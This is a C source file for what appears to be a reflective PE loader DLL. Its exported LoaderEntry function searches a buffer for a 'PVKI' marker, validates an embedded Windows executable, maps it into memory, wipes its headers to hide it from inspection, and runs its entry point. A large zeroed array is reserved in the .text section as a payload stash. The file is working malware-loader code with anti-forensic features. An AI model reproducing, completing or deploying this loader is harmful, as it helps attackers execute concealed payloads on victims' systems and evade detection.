
#include "common.h"

#define MARK "PVKI"
void *g_payload_ptr=0;
unsigned long g_payload_len=0;

void *pvk_memcpy(void*d,const void*s,unsigned long n){unsigned char*a=d;const unsigned char*b=s;while(n--)*a++=*b++;return d;}
int pvk_memcmp(const void*a1,const void*b1,unsigned long n){const unsigned char*a=a1,*b=b1;while(n--){if(*a!=*b)return *a-*b;a++;b++;}return 0;}

int operand_find(void *mb, unsigned long ml)
{
    unsigned char *p=(unsigned char*)mb;
    if(!p||ml<12) return 1;
    for(unsigned long i=0;i+12<=ml;i++){
        if(pvk_memcmp(p+i,MARK,4)) continue;
        unsigned long len=*(unsigned long*)(p+i+4);
        unsigned long off=i+8;
        if(!len||len>ml||off+len>ml) continue;
        unsigned char *d=p+off;
        if(d[0]!='M'||d[1]!='Z') continue;
        uint32_t pe=*(uint32_t*)(d+0x3C);
        if(pe==0||pe>0x1000) continue;
        if(*(uint32_t*)(d+pe)!=PE_MAGIC_NT) continue;
        g_payload_ptr=d; g_payload_len=len;
        return 0;
    }
    return 2;
}

__declspec(dllexport) int LoaderEntry(void *mb, unsigned long ml)
{
    MODULE_MAP m={0};
    if(operand_find(mb,ml)){ logmsg("[-] payload not found"); return 1; }
    logmsg("[+] payload %lu @ %p", g_payload_len, g_payload_ptr);
    int rc=pe_map(g_payload_ptr,&m);
    if(rc){ logmsg("[-] map rc=%d", rc); return 2; }
    logmsg("[+] mapped %p size %lu", m.base, m.size);
    FlushInstructionCache(GetCurrentProcess(), m.base, m.size);
    rc=wipe_headers(&m,g_payload_ptr);
    logmsg(rc?"[!] wipe rc=%d":"[+] headers wiped", rc);
    logmsg("[*] entry %p", m.entry);
    ((void(__fastcall*)(void))m.entry)();
    logmsg("[+] returned");
    return 0;
}

/* operand stash reserve: keeps .text large from the start */
__attribute__((section(".text"), used, aligned(16)))
const unsigned char g_stash[512*1024] = {0};
